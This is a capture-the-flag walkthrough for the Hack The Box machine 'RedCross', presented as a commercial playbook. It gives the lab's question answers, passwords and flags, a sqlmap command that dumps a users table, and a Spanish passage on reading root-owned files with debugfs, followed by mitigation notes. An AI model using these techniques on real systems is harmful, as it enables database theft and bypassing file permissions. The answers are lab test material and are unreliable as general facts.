# ⚡ SecLabs Playbook: RedCross

![SecLabs](https://img.shields.io/badge/SecLabs-Offensive%20Playbook-0ea5e9?style=flat-square) ![Platform](https://img.shields.io/badge/Lab-Hack%20The%20Box-22c55e?style=flat-square) ![OS](https://img.shields.io/badge/OS-Linux-f97316?style=flat-square) ![Difficulty](https://img.shields.io/badge/Tier-Medium-8b5cf6?style=flat-square)

> **SecLabs Guides Field Runbook** — Step-by-step offensive playbook for **RedCross** (Hack The Box). Full interactive certification tracks and enterprise runbooks are available on **[seclabs-guides.pages.dev](https://seclabs-guides.pages.dev)**.

---

## 0x01 · Lab Blueprint

| Field | Value |
| :--- | :--- |
| **Machine** | `RedCross` |
| **Platform** | Hack The Box |
| **OS** | Linux |
| **Tier** | Medium |
| **CVE(s)** | N/A |
| **Initial Entry** | CMS/plugin vulnerable (upload) |
| **Escalation Path** | debugfs |
| **Maintainer** | SecLabs Offensive Engineering |

---

## 0x02 · Kill-Chain Breakdown

| Stage | Phase | Focus |
| :---: | :--- | :--- |
| **01** | **Discovery** | Port scanning, daemon fingerprinting, and virtual-host/service mapping |
| **02** | **Enumeration** | Endpoint inspection, banner analysis, and credential/CVE discovery |
| **03** | **Foothold** | CMS/plugin vulnerable (upload) |
| **04** | **Privilege Escalation** | debugfs |
| **05** | **Post-Exploitation** | Proof capture, lateral movement checks, and defensive validation |

---

## 0x03 · Execution Log & Evidence

> **Assessment Query / Target Milestone:** How many open TCP ports are listening on RedCross?

* **Observed Evidence / Output:** 3

![step_01.png](./images/step_01.png)

> **Assessment Query / Target Milestone:** What is the relative path of the PDF file on the webserver?

* **Observed Evidence / Output:** /documentation/account-signup.pdf

![step_02.png](./images/step_02.png)

**When following the instructions to request access, what password is returned for the guest user?**

* **Observed Evidence / Output:** guest

![step_03.png](./images/step_03.png)

![step_04.png](./images/step_04.png)

![step_05.png](./images/step_05.png)

> **Assessment Query / Target Milestone:** What HTTP GET parameter is vulnerable to SQL injection?

* **Observed Evidence / Output:** O

![step_06.png](./images/step_06.png)

![step_07.png](./images/step_07.png)

```jsx
sqlmap -r req -v3 --delay=1 --batch --dump D redcross -T users
```

![step_08.png](./images/step_08.png)

> **Assessment Query / Target Milestone:** What is the charles user's password?

* **Observed Evidence / Output:** cookiemonster

![step_09.png](./images/step_09.png)

![step_10.png](./images/step_10.png)

![step_11.png](./images/step_11.png)

![step_12.png](./images/step_12.png)

![step_13.png](./images/step_13.png)

> **Assessment Query / Target Milestone:** What other subdomain of redcross.htb returns a different site?

* **Observed Evidence / Output:** admin.redcross.htb

![step_14.png](./images/step_14.png)

**There are two options in the IT Admin panel. One is "User Management". What is the other?**

* **Observed Evidence / Output:** Network Access

![step_15.png](./images/step_15.png)

![step_16.png](./images/step_16.png)

**Once the firewall is lifted, what port serves an email-related service?**

* **Observed Evidence / Output:** 1025

![step_17.png](./images/step_17.png)

> **Assessment Query / Target Milestone:** What is the name and version of the SMTP server running on RedCross?

* **Observed Evidence / Output:** Haraka 2.8.8

![step_18.png](./images/step_18.png)

> **Assessment Query / Target Milestone:** What user is the Haraka mail server running as?

* **Observed Evidence / Output:** penelope

![step_19.png](./images/step_19.png)

**Submit the flag located in the penelope user's home directory.**

* **Observed Evidence / Output:** b471c7417317a76f1583273801e3df03

![step_20.png](./images/step_20.png)

![step_21.png](./images/step_21.png)

> **Assessment Query / Target Milestone:** What is the password for the unixusrmgr user in the PostgreSQL database?

* **Observed Evidence / Output:** dheu%7wjx8B&

![step_22.png](./images/step_22.png)

> **Assessment Query / Target Milestone:** What table in the database contains information about temporary users created by the website?

* **Observed Evidence / Output:** passwd_table

![step_23.png](./images/step_23.png)

**Submit the flag located in the root user's home directory.**

* **Observed Evidence / Output:** 800d55a83e0aaab0fd5547542e71a4d5

![step_24.png](./images/step_24.png)

![step_25.png](./images/step_25.png)

> 
> 
> 
> ### Qué pasó (resumen)
> 
> 1. Encontraste la utilidad:
> 
> ```bash
> find / -name debugfs 2>/dev/null
> ./sbin/debugfs
> 
> ```
> 
> 1. Abriste la partición raíz:
> 
> ```bash
> ./sbin/debugfs /dev/sda1
> 
> ```
> 
> 1. Desde el prompt de `debugfs` leíste el archivo directamente dentro del FS:
> 
> ```
> debugfs:  cat root/root.txt
> 
> ```
> 
> (Equivalente no interactivo:)
> 
> ```bash
> debugfs -R 'cat /root/root.txt' /dev/sda1
> 
> ```
> 
> ### Por qué funciona
> 
> `debugfs` (de e2fsprogs) opera a **nivel de bloques** en sistemas ext*, por lo que **no respeta los permisos UNIX** del kernel. Si puedes abrir `/dev/sda1`, puedes leer cualquier ruta interna del FS.
> 
> ### “Cita” lista para tu writeup
> 
> > Abusé de debugfs para leer directamente la partición ext4 y así bypassar los permisos de UNIX. Al abrir /dev/sda1 con debugfs pude ejecutar cat /root/root.txt desde el propio prompt de la herramienta, recuperando la flag de root sin elevar privilegios por el camino. Este vector sólo es posible porque el dispositivo de bloque era legible para mi usuario (misconfiguración típica en entornos CTF).
> > 
> 
> ### Notas y mitigación
> 
> - En sistemas sanos, `/dev/sda1` suele ser `root:disk` y `0600`; usuarios normales **no** deberían poder abrirlo.
> - Mitigar: permisos estrictos en `/dev/*`, no instalar `debugfs` para usuarios, y evitar exponer el dispositivo de bloque a cuentas no privilegiadas.

---

## 0x04 · Hardening & Verification Matrix

| Vector | Remediation Control | Verification Command |
| :--- | :--- | :--- |
| **CMS/plugin vulnerable (upload)** | Deploy vendor security patches, disable PHP execution in static folders, and implement reverse proxy rate limits. | `curl -I -s -o /dev/null -w "HTTP Status: %{http_code}" http://$TARGET_IP/uploads/shell.php` |
| **debugfs** | Apply OS kernel security updates and implement centralized secret management. | `uname -r && apt-get -s upgrade | grep -i security` |

---

## 0x05 · MITRE ATT&CK Reference

| Tactic | Technique ID | Technique Name | Technical Application in Engagement |
| :--- | :--- | :--- | :--- |
| **Reconnaissance** | `T1595.002` | Active Scanning: Vulnerability Scanning | Automated and manual port scanning, banner grabbing, and service discovery |
| **Initial Access** | `T1190` | Exploit Public-Facing Application | Exploitation of exposed network/web service (CMS/plugin vulnerable (upload)) |
| **Execution** | `T1059` | Command and Scripting Interpreter | Interactive reverse shell execution and remote command dispatch |
| **Privilege Escalation** | `T1068 / T1548` | Abuse Elevation Control Mechanism / Exploitation | Local elevation to administrative/root privileges (debugfs) |

---

### 🔐 Master Certification Runbooks (SecLabs Guides)

- 🌐 **Interactive Guides Portal:** [https://seclabs-guides.pages.dev](https://seclabs-guides.pages.dev)
- 🛒 **Instant License Store:** [https://seclabs-guides.myshoppex.io](https://seclabs-guides.myshoppex.io)
- 💬 **Telegram Support:** [@seclabs_support](https://t.me/seclabs_support)
